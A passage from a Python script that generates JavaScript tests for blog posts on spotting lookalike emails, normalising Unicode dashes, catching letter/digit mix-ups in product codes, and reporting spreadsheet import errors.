  assert(!same("RNIA", "MIA") && same("rnia", "mia")); // why lowercase
});
ok("le: cleanEmail", () => {
  assert.strictEqual(cleanEmail(null), ""); assert.strictEqual(cleanEmail(undefined), "");
  assert.strictEqual(cleanEmail(42), "42");
  assert.strictEqual(cleanEmail("  Jose\u0301@X.io "), "jos\u00e9@x.io");
  assert.strictEqual(cleanEmail("\ufeff\u00a0"), "");
});
ok("le: the example prints what its comments say", () => {
  const src = %%LE_EXAMPLE_JSON%%;
  const logs = [];
  new Function("prototypes", "findLookalikeEmails", "console", src)(prototypes, findLookalikeEmails, { log: (line) => logs.push(line) });
  const expected = src.split("\n").filter((l) => /^\/\/ Row /.test(l)).map((l) => l.slice(3));
  assert.strictEqual(expected.length, 3);
  assert.deepStrictEqual(logs, expected);
});
ok("le: fields, order, empty cells, numbers and the decision-table examples", () => {
  // Cyrillic a: one known match, odd character listed; value trimmed and cleaned.
  assert.deepStrictEqual(find([" Bo@Ex\u0430mple.com "], ["BO@example.com ", null, undefined, ""]),
    [{ index: 0, email: "bo@ex\u0430mple.com", looksLike: ["bo@example.com"], knownMatches: ["bo@example.com"], oddChars: ["\u0430"] }]);
  // rn for m: one known match, no odd characters.
  assert.deepStrictEqual(find(["rnia@example.com"], ["mia@example.com"])[0].oddChars, []);
  // Several known matches: stored first, no single suggestion.
  assert.deepStrictEqual(find(["b\u043ebl@example.com"], ["bob1@example.com", "bobl@example.com"])[0].knownMatches,
    ["bob1@example.com", "bobl@example.com"]);
  // Several known matches without odd characters.
  const several = find(["mia1@example.com"], ["mial@example.com", "rnial@example.com"])[0];
  assert.deepStrictEqual([several.knownMatches, several.oddChars], [["mial@example.com", "rnial@example.com"], []]);
  // Two rows of the file look alike: both reported, each pointing at the other.
  assert.deepStrictEqual(find(["mia@example.com", "rnia@example.com"]).map((p) => [p.index, p.looksLike, p.knownMatches]),
    [[0, ["rnia@example.com"], []], [1, ["mia@example.com"], []]]);
  // Stored first, then the file's spellings in file order, each once.
  assert.deepStrictEqual(find(["rnia@example.com", "mi\u0430@example.com", "rnia@example.com"], ["mia@example.com"])[0].looksLike,
    ["mia@example.com", "mi\u0430@example.com"]);
  assert.strictEqual(find(Array(300).fill("rnia@x.io").concat(["mia@x.io"]))[0].looksLike.length, 1);
  // Exact stored emails and exact repeats are not reported, also with case differences.
  assert.deepStrictEqual(find(["a@x.io", "A@X.io", "", null, undefined], ["a@x.io"]), []);
  assert.deepStrictEqual(find(["mia@x.io", "rnia@x.io"], ["mia@x.io", "RNIA@x.io"]), []);
  // index keeps its place past empty cells.
  assert.strictEqual(find(["", null, "bo@ex\u0430mple.com"], ["bo@example.com"])[0].index, 2);
  // Numbers are compared as text.
  assert.deepStrictEqual(find([10, "l0"], [10]).map((p) => p.email), ["l0"]);
  // Accents: different emails, not reported. Decomposed accents equal composed ones.
  assert.deepStrictEqual(find(["jos\u00e9@x.io"], ["jose@x.io"]), []);
  assert.deepStrictEqual(find(["jose\u0301@x.io"], ["jos\u00e9@x.io"]), []);
  // Without stored emails nothing gets a suggestion.
  assert(find(["mia@x.io", "rnia@x.io"]).every((p) => p.knownMatches.length === 0));
});
ok("le: oddChars counts, invisible-only cells, trim", () => {
  assert.deepStrictEqual(find(["bo@exa\u200bmple.com"], ["bo@example.com"])[0].oddChars, ["\u200b"]);
  assert.deepStrictEqual(find(["rn\u00fcller@x.de"], ["m\u00fcller@x.de"])[0].oddChars, []);
  // Stored already has one Cyrillic a; the import has two: still listed.
  assert.deepStrictEqual(find(["\u0430nn\u0430@x.io"], ["\u0430nna@x.io"])[0].oddChars, ["\u0430"]);
  assert.deepStrictEqual(find(["\u0430nna@x.io"], ["\u0430nna@x.io", "anna@x.io"]), []);
  assert.deepStrictEqual(oddChars("\u0430nna", ["\u0430nna", "anna"]), []);
  // A cell of only invisible characters: reported, no candidates.
  assert.deepStrictEqual(find(["\u200b", "a@x.io"], ["a@x.io", "\u200d"]),
    [{ index: 0, email: "\u200b", looksLike: [], knownMatches: [], oddChars: ["\u200b"] }]);
  // Spaces, no-break spaces and BOM are trimmed away: empty, skipped.
  assert.deepStrictEqual(find(["\ufeff", "\u00a0 ", "  "]), []);
});
ok("le: limits the post states", () => {
  assert(same("arnie@example.com", "amie@example.com"));
  assert(!same("bo@example.com", "bo@exmaple.com"));
  assert.deepStrictEqual(find(["bo+news@example.com", "b.o@example.com"], ["bo@example.com"]), []);
  const puny = require("url").domainToASCII("ex\u0430mple.com");
  assert(puny.startsWith("xn--"));
  assert.strictEqual(require("url").domainToUnicode(puny), "ex\u0430mple.com");
  assert.deepStrictEqual(find(["bo@" + puny], ["bo@example.com"]), []);
  assert.strictEqual(find(["bo@" + require("url").domainToUnicode(puny)], ["bo@example.com"]).length, 1);
  assert(same("sku-io", "sku-io") && !same("sku-io", "sku-10") && same("SKU-IO", "SKU-10"));
});
ok("le: the stored-key snippet gives the same result as passing every stored email", () => {
  const column = ["bo@ex\u0430mple.com", "RNIA@example.com", " Kim@Example.com", "arnie@example.com", null];
  const got = new Function("emailKey", "prototypes", "column", %%LE_STORED_JSON%% + "\nreturn { emailKey: (e) => emailKey(e, prototypes), importKeys };")(emailKey, prototypes, column);
  const stored = ["bo@example.com", "Mia@example.com", "kim@example.com", "amie@example.com", "zed@example.com"];
  const rows = stored.map((email) => ({ email, key: got.emailKey(email) }));
  assert(!got.importKeys.includes(""));
  const storedMatches = rows.filter((row) => got.importKeys.includes(row.key)).map((row) => row.email);
  assert.deepStrictEqual(storedMatches, ["bo@example.com", "Mia@example.com", "kim@example.com", "amie@example.com"]);
  assert.deepStrictEqual(find(column, storedMatches), find(column, stored));
  assert.strictEqual(find(column, storedMatches).length, 3);
  // A key built from the raw value would miss Mia.
  assert.notStrictEqual(skeleton("Mia@example.com", prototypes), got.emailKey("rnia@example.com"));
  assert.strictEqual(got.emailKey("Mia@example.com"), got.emailKey("rnia@example.com"));
});
ok("le: 20,000 rows take under a second", () => {
  const column = Array.from({ length: 20000 }, (_, i) => `user${i}@example.com`);
  column.push("user1@ex\u0430mple.com");
  const start = Date.now();
  const problems = find(column, ["user1@example.com"]);
  assert(Date.now() - start < 1000);
  assert.deepStrictEqual(problems.map((p) => p.index), [20000]);
});
ok("le: the load snippet works and refuses a bad response", async () => {
  const run = (fetch) => new (Object.getPrototypeOf(async () => {}).constructor)(
    "fetch", "parseConfusables", %%LE_LOAD_JSON%% + "\nreturn prototypes;")(fetch, parseConfusables);
  const reply = (status, body) => async () => ({ ok: status === 200, status, text: async () => body });
  assert.strictEqual((await run(reply(200, leText))).size, 6712);
  await assert.rejects(run(reply(404, "Not found")), /HTTP 404/);
  await assert.rejects(run(reply(200, "<!doctype html><html></html>")), /line 1: not/);
});
ok("le: snippets have no invisible or Cyrillic characters", () => {
  for (const s of %%LE_ALL_JSON%%) {
    assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
    assert(!/[\u0370-\u04ff]/.test(s));
  }
});
}
"""
for _k in _le_names:
    LE_TESTS = LE_TESTS.replace("%%" + _k + "%%", globals()[_k])
    LE_TESTS = LE_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
LE_TESTS = LE_TESTS.replace("%%LE_TABLE_JSON%%", _json.dumps(_le_table))
LE_TESTS = LE_TESTS.replace("%%LE_ALL_JSON%%", _json.dumps([globals()[k] for k in _le_names]))
assert "%%" not in LE_TESTS
out += LE_TESTS

# --- blog/normalize-unicode-dashes-hyphen-javascript ---
_nd_names = ["ND_PROBLEM", "ND_DASH_REGEX", "ND_FUNCTION", "ND_USE"]
_nd_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/normalize-unicode-dashes-hyphen-javascript.html")).read()
_nd_table = []
for _v, _row in _re.findall(r'<tr class="nd" data-v="([^"]*)">(.*?)</tr>', _nd_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    _ch = _v.encode().decode("unicode_escape")
    assert _cells[0] == _ch, (_v, _cells[0])
    _cp, _nm = _cells[1].split(" ", 1)
    assert _cp == "U+%04X" % ord(_ch), _cells[1]
    # Names in the table are checked against Python's Unicode database (lowercase, "full-width"/"half-width" spelled out, kanji described).
    _real = _ud.name(_ch).lower()
    _expect = {"ー": "katakana-hiragana prolonged sound mark", "ｰ": "halfwidth katakana-hiragana prolonged sound mark", "一": "cjk unified ideograph-4e00"}
    _ok = {"ー": "long vowel mark", "ｰ": "half-width long vowel mark", "一": 'kanji "one"', "－": "full-width hyphen-minus", "～": "full-width tilde"}
    if _ch in _expect: assert _real == _expect[_ch], _real
    if _ch in _ok: assert _nm == _ok[_ch], _nm
    else: assert _nm == _real, (_nm, _real)
    _nd_table.append([_ch, _cells])
assert len(_nd_table) == 13, len(_nd_table)
assert _ud.name("－") == "FULLWIDTH HYPHEN-MINUS"
ND_TESTS = r"""
// --- blog/normalize-unicode-dashes-hyphen-javascript ---
{
%%ND_FUNCTION%%
const ndUse = (fn) => new Function("normalizeDashes", "codePoint", %%ND_USE_JSON%%.replace(/\nconst column[\s\S]*$/, "\nreturn checkCodeCell;"))(fn, codePoint);
const checkCodeCell = ndUse(normalizeDashes);
const hex = (s) => [...s].map((c) => "U+" + c.codePointAt(0).toString(16).toUpperCase().padStart(4, "0")).join(" ");

ok("nd: the problem lines give what the comment says", () => {
  const src = %%ND_PROBLEM_JSON%%;
  assert.deepStrictEqual(new Function(src.replace(/\nimported\.filter/, "\nreturn imported.filter"))(), []);
  for (const code of ["AB–200", "AB−200", "SKUー10"]) assert.strictEqual(normalizeDashes(code).code === "AB-200" || normalizeDashes(code).code === "SKU-10", true);
});
ok("nd: the naive \\p{Dash} replace does what the post says", () => {
  const naive = new Function(%%ND_DASH_REGEX_JSON%%.split("\n\nnaive(")[0] + "\nreturn naive;")();
  assert.strictEqual(naive("SKUー10"), "SKUー10");
  assert.strictEqual(naive("AB〜12"), "AB-12");
  assert(%%ND_DASH_REGEX_JSON%%.includes('naive("SKU\\u30fc10"); // "SKU\\u30fc10" - unchanged'));
  assert(%%ND_DASH_REGEX_JSON%%.includes('naive("AB\\u301c12");  // "AB-12"'));
});
ok("nd: every table row matches the code", () => {
  for (const [ch, [, , dash, nfkc, nd]] of %%ND_TABLE_JSON%%) {
    assert.strictEqual(/\p{Dash}/u.test(ch) ? "yes" : "no", dash, hex(ch));
    const n = ch.normalize("NFKC");
    assert.strictEqual(n === ch ? "unchanged" : n < "\x7f" ? hex(n) + " (" + n + ")" : hex(n), nfkc, hex(ch));
    const mid = normalizeDashes("AB" + ch + "12");
    const end = normalizeDashes("AB" + ch);
    let got;
    if (mid.code === "AB-12" && end.code === "AB-") got = "-";
    else if (mid.code === "AB-12" && end.code === "AB" + ch && end.unsure.length === 1 && normalizeDashes("コ" + ch + "ヒ").code === "コ" + ch + "ヒ" && normalizeDashes("コ" + ch + "ヒ").unsure.length === 0) got = "- between ASCII letters or digits";
    else if (mid.code === "AB" + ch + "12" && mid.unsure.length === 1 && mid.replaced.length === 0) got = "flagged";
    else if (mid.code === "AB" + ch + "12" && mid.unsure.length === 0 && mid.replaced.length === 0) got = "unchanged";
    assert.strictEqual(got, nd, hex(ch));
  }
});
ok("nd: the three groups and the Unicode facts the post states", () => {
  assert.strictEqual(process.versions.unicode, "17.0");
  for (const ch of HYPHEN_BETWEEN_ASCII) assert(/\p{L}/u.test(ch) && !/\p{Dash}/u.test(ch), hex(ch));
  assert(/\p{scx=Hira}/u.test("ー") && /\p{scx=Kana}/u.test("ー") && /\p{scx=Kana}/u.test("ｰ"));
  assert(/\p{L}/u.test("一") && !/\p{Dash}/u.test("一") && !/\p{Dash}/u.test("～") && "～".normalize("NFKC") === "~" && !/\p{Dash}/u.test("\u00ad"));
  assert.deepStrictEqual(normalizeDashes("AB一12"), { code: "AB一12", replaced: [], unsure: [] });
  for (const ch of ALWAYS_HYPHEN) assert(/\p{Dash}/u.test(ch), hex(ch));
  assert.strictEqual("ｰ".normalize("NFKC"), "ー");
  assert.strictEqual("‑".normalize("NFKC"), "‐");
  // Every \p{Dash} character in Node 22 is either replaced or flagged.
  for (let c = 0; c <= 0x10ffff; c++) {
    if (c >= 0xd800 && c <= 0xdfff) continue;
    const ch = String.fromCodePoint(c);
    if (!/\p{Dash}/u.test(ch) || ch === "-") continue;
    const r = normalizeDashes("A" + ch + "1");
    assert(r.replaced.length + r.unsure.length === 1, hex(ch));
    // Same decision before and after NFKC, so step 1 alone and step 2 agree.
    const k = normalizeDashes("A" + ch.normalize("NFKC") + "1");
    assert.strictEqual(r.replaced.length, k.replaced.length + (ch.normalize("NFKC") === "-" ? 1 : 0), hex(ch));
  }
});
ok("nd: edge cases", () => {
  assert.deepStrictEqual(normalizeDashes("コーヒー-01"), { code: "コーヒー-01", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes("第一"), { code: "第一", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes("SKUー"), { code: "SKUー", replaced: [], unsure: ["U+30FC"] });
  assert.deepStrictEqual(normalizeDashes("ーSKU"), { code: "ーSKU", replaced: [], unsure: ["U+30FC"] });
  assert.deepStrictEqual(normalizeDashes("SKUーー10").unsure, ["U+30FC"]);
  assert.deepStrictEqual(normalizeDashes("ＳＫＵー１０"), { code: "ＳＫＵー１０", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes("ＳＫＵー１０".normalize("NFKC")).code, "SKU-10");
  assert.deepStrictEqual(normalizeDashes("A–B–C−D"), { code: "A-B-C-D", replaced: ["U+2013", "U+2212"], unsure: [] });
  assert.deepStrictEqual(normalizeDashes(null), { code: "", replaced: [], unsure: [] });
  assert.deepStrictEqual(normalizeDashes(undefined).code, "");
  assert.deepStrictEqual(normalizeDashes(123).code, "123");
  assert.deepStrictEqual(normalizeDashes("-5").code, "-5");
  // An emoji (two UTF-16 units) next to the mark is one neighbour, not ASCII.
  assert.deepStrictEqual(normalizeDashes("Aー😀").unsure, ["U+30FC"]);
  assert.strictEqual(normalizeDashes("😀–😀").code, "😀-😀");
  // Only dashes change.
  assert.strictEqual(normalizeDashes("Ａb C​").code, "Ａb C​");
});
ok("nd: checkCodeCell example prints what the comments say", () => {
  const src = %%ND_USE_JSON%%;
  const lines = [];
  new Function("normalizeDashes", "codePoint", "console", src)(normalizeDashes, codePoint, { log: (s) => lines.push(s) });
  const want = src.split("\n").filter((l) => l.startsWith("// {")).map((l) => l.slice(3));
  assert.strictEqual(want.length, 5);
  assert.deepStrictEqual(lines, want);
});
ok("nd: checkCodeCell rejects what it must", () => {
  assert.deepStrictEqual(checkCodeCell("AB--200"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("-AB"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB––200"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell(""), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell(null), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB 200"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell(" AB200 "), { code: "AB200", note: "" });
  assert.deepStrictEqual(checkCodeCell("AB⸺1"), { error: "unclear dash U+2E3A" });
  assert.deepStrictEqual(checkCodeCell("ＡＢ－２"), { code: "AB-2", note: "replaced U+FF21 U+FF22 U+FF0D U+FF12" });
  assert.deepStrictEqual(checkCodeCell("ABｰ12"), { code: "AB-12", note: "replaced U+FF70" });
  assert.deepStrictEqual(checkCodeCell("ab\u2011c"), { code: "ab-c", note: "replaced U+2011" });
  assert.deepStrictEqual(checkCodeCell("AB-\u2460"), { code: "AB-1", note: "replaced U+2460" });
  assert.deepStrictEqual(checkCodeCell("AB\u00ad12"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB一12"), { error: "not a valid code" });
  assert.deepStrictEqual(checkCodeCell("AB\u250012"), { error: "not a valid code" });
  assert.strictEqual(checkCodeCell("A\u2013B-C").note, "replaced U+2013");
});
ok("nd: same results in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP nd chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    const inputs = ["AB–200", "SKUー10", "コーヒー-01", "AB〜12", "SKUー", "Aー😀", "AB⸺1", "ABｰ12", null, 123];
    const got = await page.evaluate(([src, inputs]) => new Function(src + "\nreturn normalizeDashes;")()  && inputs.map((v) => new Function(src + "\nreturn normalizeDashes;")()(v)), [%%ND_FUNCTION_JSON%%, inputs]);
    assert.deepStrictEqual(got, inputs.map(normalizeDashes));
  } finally { await browser.close(); }
});
ok("nd: snippets have no invisible or non-ASCII characters", () => {
  for (const s of %%ND_ALL_JSON%%) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
}
"""
for _k in _nd_names:
    ND_TESTS = ND_TESTS.replace("%%" + _k + "%%", globals()[_k])
    ND_TESTS = ND_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
ND_TESTS = ND_TESTS.replace("%%ND_TABLE_JSON%%", _json.dumps(_nd_table))
ND_TESTS = ND_TESTS.replace("%%ND_ALL_JSON%%", _json.dumps([globals()[k] for k in _nd_names]))
assert "%%" not in ND_TESTS
out += ND_TESTS

# --- blog/catch-letter-digit-mixups-product-codes-javascript ---
_ld_names = ["LD_PROBLEM", "LD_KEY", "LD_CHECK", "LD_EXAMPLE", "LD_MESSAGE", "LD_GROUPS"]
_ld_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/catch-letter-digit-mixups-product-codes-javascript.html")).read()
_ld_table = []
for _st, _im, _row in _re.findall(r'<tr class="ld" data-stored="([^"]*)" data-imported="([^"]*)">(.*?)</tr>', _ld_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    assert _cells[0] == _st and _cells[1] == _im, (_st, _im, _cells)
    _ld_table.append([_st, _im, _cells[2], _cells[3]])
assert len(_ld_table) == 12, len(_ld_table)
LD_TESTS = r"""
// --- blog/catch-letter-digit-mixups-product-codes-javascript ---
{
%%LD_KEY%%
%%LD_CHECK%%
const ldSrc = %%LD_KEY_JSON%% + "\n" + %%LD_CHECK_JSON%%;
const ldMore = { ...LOOKALIKES, ...MORE_LOOKALIKES };
const ldStatus = (imported, stored, map) => checkProductCodes([imported], [stored], map)[0].status;

ok("ld: the problem lines give what the comment says", () => {
  const src = %%LD_PROBLEM_JSON%%;
  assert.deepStrictEqual(new Function(src.replace(/\nimported\.filter/, "\nreturn imported.filter"))(), []);
  for (const code of ["SKU-IO", "sku-lo"]) assert.strictEqual(lookalikeKey(code), lookalikeKey("SKU-10"));
  assert.strictEqual(lookalikeKey("AB-2OO"), lookalikeKey("AB-200"));
});
ok("ld: lookalikeKey", () => {
  assert.strictEqual(lookalikeKey("sku-lo"), "SKU-10");
  assert.strictEqual(lookalikeKey("BOX-7"), "B0X-7");
  assert.strictEqual(lookalikeKey("SKU-L1"), "SKU-11");
  assert.strictEqual(lookalikeKey("i"), "1");
  assert.strictEqual(lookalikeKey("SKU-5"), "SKU-5");
  assert.strictEqual(lookalikeKey("SB-Z", ldMore), "58-2");
  assert.strictEqual(lookalikeKey("Q-D"), "Q-D");
  assert.strictEqual(lookalikeKey(""), "");
  // Idempotent and case-blind, so stored and imported codes compare by one rule.
  for (const c of ["sku-lo", "AB-2OO", "BOX-7", "zz-sb-1", "a"]) {
    for (const m of [LOOKALIKES, ldMore]) {
      assert.strictEqual(lookalikeKey(lookalikeKey(c, m), m), lookalikeKey(c, m), c);
      assert.strictEqual(lookalikeKey(c.toLowerCase(), m), lookalikeKey(c.toUpperCase(), m), c);
    }
  }
  // The map keys are uppercase ASCII letters and the values digits.
  for (const m of [LOOKALIKES, MORE_LOOKALIKES]) for (const [k, v] of Object.entries(m)) assert(/^[A-Z]$/.test(k) && /^[0-9]$/.test(v));
});
ok("ld: example prints what the comments say", () => {
  const src = %%LD_EXAMPLE_JSON%%;
  const lines = [];
  new Function("checkProductCodes", "console", src)(checkProductCodes, { log: (...a) => lines.push(a.join(" ")) });
  const want = src.split("\n").filter((l) => /^\/\/ \d/.test(l)).map((l) => l.slice(3));
  assert.strictEqual(want.length, 8);
  assert.deepStrictEqual(lines, want);
});
ok("ld: message example gives what the comments say", () => {
  const src = %%LD_EXAMPLE_JSON%%.split("\n\ncheckProductCodes(")[0] + "\n" + %%LD_MESSAGE_JSON%%;
  const out = new Function("checkProductCodes", src.replace(/\nlookalikeMessage\(results\[1\], results\);/, "\nconst a = lookalikeMessage(results[1], results);").replace(/\nlookalikeMessage\(results\[4\], results\);/, "\nconst b = lookalikeMessage(results[4], results);") + "\nreturn [a, b, lookalikeMessage];")(checkProductCodes);
  const want = %%LD_MESSAGE_JSON%%.split("\n").filter((l) => l.startsWith('// "')).map((l) => JSON.parse(l.slice(3)));
  assert.deepStrictEqual(out.slice(0, 2), want);
  // With two title rows above the header, cell 0 is row 4.
  assert.match(out[2]({ code: "X", status: "lookalike", similarStored: [], similarCells: [0] }, [{ code: "CD-11" }], 3), /CD-11 in row 4\./);
  // Other statuses give no message instead of throwing.
  for (const r of checkProductCodes(["SKU-10", "NEW-1", ""], ["SKU-10"])) assert.strictEqual(out[2](r, []), "");
  // A code on many rows is named once; lowercase spellings join their uppercase code.
  const many = ["CD-1L", ...Array(300).fill("CD-11"), "cd-11", "CD-I1"];
  const res = checkProductCodes(many, []);
  assert.strictEqual(out[2](res[0], res), "CD-1L looks like CD-11 in rows 3, 4, 5 and 298 more, CD-I1 in row 304. Check that it is the code you mean.");
  assert.strictEqual(out[2](res[0], res, 1, 500).match(/, /g).length, 301);
  assert.strictEqual(out[2]({ code: "A", status: "lookalike", similarStored: ["B", "C"], similarCells: [] }, []), "A looks like existing code B, existing code C. Check that it is the code you mean.");
});
ok("ld: SheetJS gives a number for a cell shown as 0010 unless raw: false", () => {
  const X = require(process.env.XLSX_MODULE || "xlsx");
  const sheet = { "!ref": "A1:A2", A1: { t: "s", v: "Code" }, A2: { t: "n", v: 10, z: "0000" } };
  assert.deepStrictEqual(X.utils.sheet_to_json(sheet), [{ Code: 10 }]);
  assert.deepStrictEqual(X.utils.sheet_to_json(sheet, { raw: false }), [{ Code: "0010" }]);
  assert.deepStrictEqual(checkProductCodes([10], ["10", "0010"]), [{ code: "10", status: "match" }]);
  assert.deepStrictEqual(checkProductCodes(["0010"], ["10", "0010"]), [{ code: "0010", status: "match" }]);
});
ok("ld: every table row matches the code", () => {
  for (const [stored, imported, def, more] of %%LD_TABLE_JSON%%) {
    assert.strictEqual(ldStatus(imported, stored), def, stored + " / " + imported);
    assert.strictEqual(ldStatus(imported, stored, ldMore), more, stored + " / " + imported + " (more)");
  }
});
ok("ld: rejects what it must", () => {
  const r = (v) => checkProductCodes([v], ["SKU-10"])[0];
  assert.deepStrictEqual(r(""), { status: "error", message: "empty" });
  assert.deepStrictEqual(r("   "), { status: "error", message: "empty" });
  assert.deepStrictEqual(r(null), { status: "error", message: "empty" });
  assert.deepStrictEqual(r(undefined), { status: "error", message: "empty" });
  assert.deepStrictEqual(r("\u00a0"), { status: "error", message: "empty" });
  for (const bad of ["SKU 10", "SKU--10", "-SKU", "SKU-", "sku\u01310", "sku-\u0131o", "\uff33\uff2b\uff35-10", "SKU\u201310", "SKU-1\u200b0", "SKU_10", "SKU-1\u039f"]) {
    assert.deepStrictEqual(r(bad), { status: "error", message: "not a valid code" }, JSON.stringify(bad));
  }
  // Why the pattern runs before toUpperCase: the dotless i uppercases to ASCII I.
  assert.strictEqual("sku\u01310".toUpperCase(), "SKUI0");
  assert(CODE_PATTERN.test("SKUI0") && !CODE_PATTERN.test("sku\u01310"));
  // Trimmed and uppercased; numbers from spreadsheet cells are accepted.
  assert.deepStrictEqual(r("  sku-10 "), { code: "SKU-10", status: "match" });
  assert.deepStrictEqual(checkProductCodes([123], []), [{ code: "123", status: "new" }]);
  assert.deepStrictEqual(checkProductCodes([], ["SKU-10"]), []);
});
ok("ld: matches, lookalikes and repeats", () => {
  // Exact match wins even when a stored lookalike exists.
  assert.deepStrictEqual(checkProductCodes(["SKU-IO"], ["SKU-10", "SKU-IO"]), [{ code: "SKU-IO", status: "match" }]);
  assert.deepStrictEqual(checkProductCodes(["SKU-1O"], ["SKU-10", "SKU-IO"]), [{ code: "SKU-1O", status: "lookalike", similarStored: ["SKU-10", "SKU-IO"], similarCells: [] }]);
  // Stored codes are trimmed and listed once.
  assert.deepStrictEqual(checkProductCodes(["SKU-10"], [" SKU-10 "]), [{ code: "SKU-10", status: "match" }]);
  assert.deepStrictEqual(checkProductCodes(["SKU-1O"], ["sku-10", "SKU-10", " SKU-10"])[0].similarStored, ["SKU-10"]);
  // Letter-heavy codes: every O, I or L is a candidate.
  assert.strictEqual(checkProductCodes(["1OT-7"], ["LOT-7"])[0].status, "lookalike");
  // Stored codes in any case.
  assert.deepStrictEqual(checkProductCodes(["sku-10"], ["Sku-10"]), [{ code: "SKU-10", status: "match" }]);
  // Exact repeats of a new code are new, not lookalikes.
  assert.deepStrictEqual(checkProductCodes(["NEW-1", "new-1"], []), [{ code: "NEW-1", status: "new" }, { code: "NEW-1", status: "new" }]);
  // A matched cell is not listed as a similar cell of a lookalike.
  assert.deepStrictEqual(checkProductCodes(["SKU-10", "SKU-IO"], ["SKU-10"])[1], { code: "SKU-IO", status: "lookalike", similarStored: ["SKU-10"], similarCells: [] });
  // Both stored and in-file lookalikes are returned.
  assert.deepStrictEqual(checkProductCodes(["SKU-IO", "SKU-1O"], ["SKU-10"])[0], { code: "SKU-IO", status: "lookalike", similarStored: ["SKU-10"], similarCells: [1] });
  // Error cells do not take part.
  assert.deepStrictEqual(checkProductCodes(["", "AB-1"], [])[1], { code: "AB-1", status: "new" });
  // The default map is what the post says.
  assert.deepStrictEqual(LOOKALIKES, { O: "0", I: "1", L: "1" });
  assert.deepStrictEqual(MORE_LOOKALIKES, { S: "5", B: "8", Z: "2" });
});
ok("ld: storedLookalikeGroups example and edge cases", () => {
  const src = %%LD_GROUPS_JSON%%;
  const fn = new Function("lookalikeKey", "LOOKALIKES", src.split("\n\nstoredLookalikeGroups(")[0] + "\nreturn storedLookalikeGroups;")(lookalikeKey, LOOKALIKES);
  assert(src.includes('storedLookalikeGroups(["SKU-10", "SKU-IO", "sku-10", "AB-200"]);\n// [["SKU-10", "SKU-IO"]]'));
  assert.deepStrictEqual(fn(["SKU-10", "SKU-IO", "sku-10", "AB-200"]), [["SKU-10", "SKU-IO"]]);
  assert.deepStrictEqual(fn([]), []);
  assert.deepStrictEqual(fn(["A-5", "A-S"]), []);
  assert.deepStrictEqual(fn([" SKU-10", "sku-1o "]), [["SKU-10", "SKU-1O"]]);
  assert.deepStrictEqual(fn(["A-5", "A-S"], { ...LOOKALIKES, ...MORE_LOOKALIKES }), [["A-5", "A-S"]]);
});
ok("ld: same results in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP ld chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    const codes = ["sku-10", "SKU-IO", "B0X-7", "CD-11", "cd-1l", "CD-11", "", "SKU 10", "sku\u01310", null, 123];
    const stored = ["SKU-10", "AB-200", "BOX-7"];
    const got = await page.evaluate(([src, codes, stored]) => new Function(src + "\nreturn checkProductCodes;")()(codes, stored), [ldSrc, codes, stored]);
    assert.deepStrictEqual(got, checkProductCodes(codes, stored));
  } finally { await browser.close(); }
});
ok("ld: snippets have no invisible or non-ASCII characters", () => {
  for (const s of %%LD_ALL_JSON%%) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
}
"""
for _k in _ld_names:
    LD_TESTS = LD_TESTS.replace("%%" + _k + "%%", globals()[_k])
    LD_TESTS = LD_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
LD_TESTS = LD_TESTS.replace("%%LD_TABLE_JSON%%", _json.dumps(_ld_table))
LD_TESTS = LD_TESTS.replace("%%LD_ALL_JSON%%", _json.dumps([globals()[k] for k in _ld_names]))
assert "%%" not in LD_TESTS
out += LD_TESTS

# --- blog/show-import-errors-by-cell-javascript ---
_err_names = ["ERR_CHECKS", "ERR_VALIDATE", "ERR_SUMMARY", "ERR_USE", "ERR_LINES", "ERR_CELLS", "ERR_SHEETJS"]
ERR_TESTS = r"""
// --- blog/show-import-errors-by-cell-javascript ---
{
%%ERR_CHECKS%%

%%ERR_VALIDATE%%

%%ERR_SUMMARY%%

const errExample = () => {
%%ERR_USE%%
  return { rows, columns, result, lines };
};
const ERR_LINES = %%ERR_LINES_JSON%%.split("\n");

ok("err: checks accept good values and reject bad ones", () => {
  assert.strictEqual(new Date(Date.UTC(2026, 1, 31)).toISOString().slice(0, 10), "2026-03-03"); // why isDate compares back
  assert.deepStrictEqual(isEmail("Yui@Example.jp"), { value: "Yui@Example.jp", key: "yui@example.jp" });
  for (const bad of ["ken@example", "yui example.jp", "@example.com", "a b@example.com", "yui@", ""]) assert.deepStrictEqual(isEmail(bad), { error: "is not an email address" }, bad);
  assert.deepStrictEqual(isEmail("a@b..c"), { value: "a@b..c", key: "a@b..c" }); // a shape check only
  assert.strictEqual(isEmail("\u200bken@example.com".trim()).value, "\u200bken@example.com"); // trim() keeps U+200B
  assert.strictEqual("\u00a0ken@example.com ".trim(), "ken@example.com"); // but removes no-break spaces
  assert.deepStrictEqual(isDate("2024-02-29"), { value: "2024-02-29" });
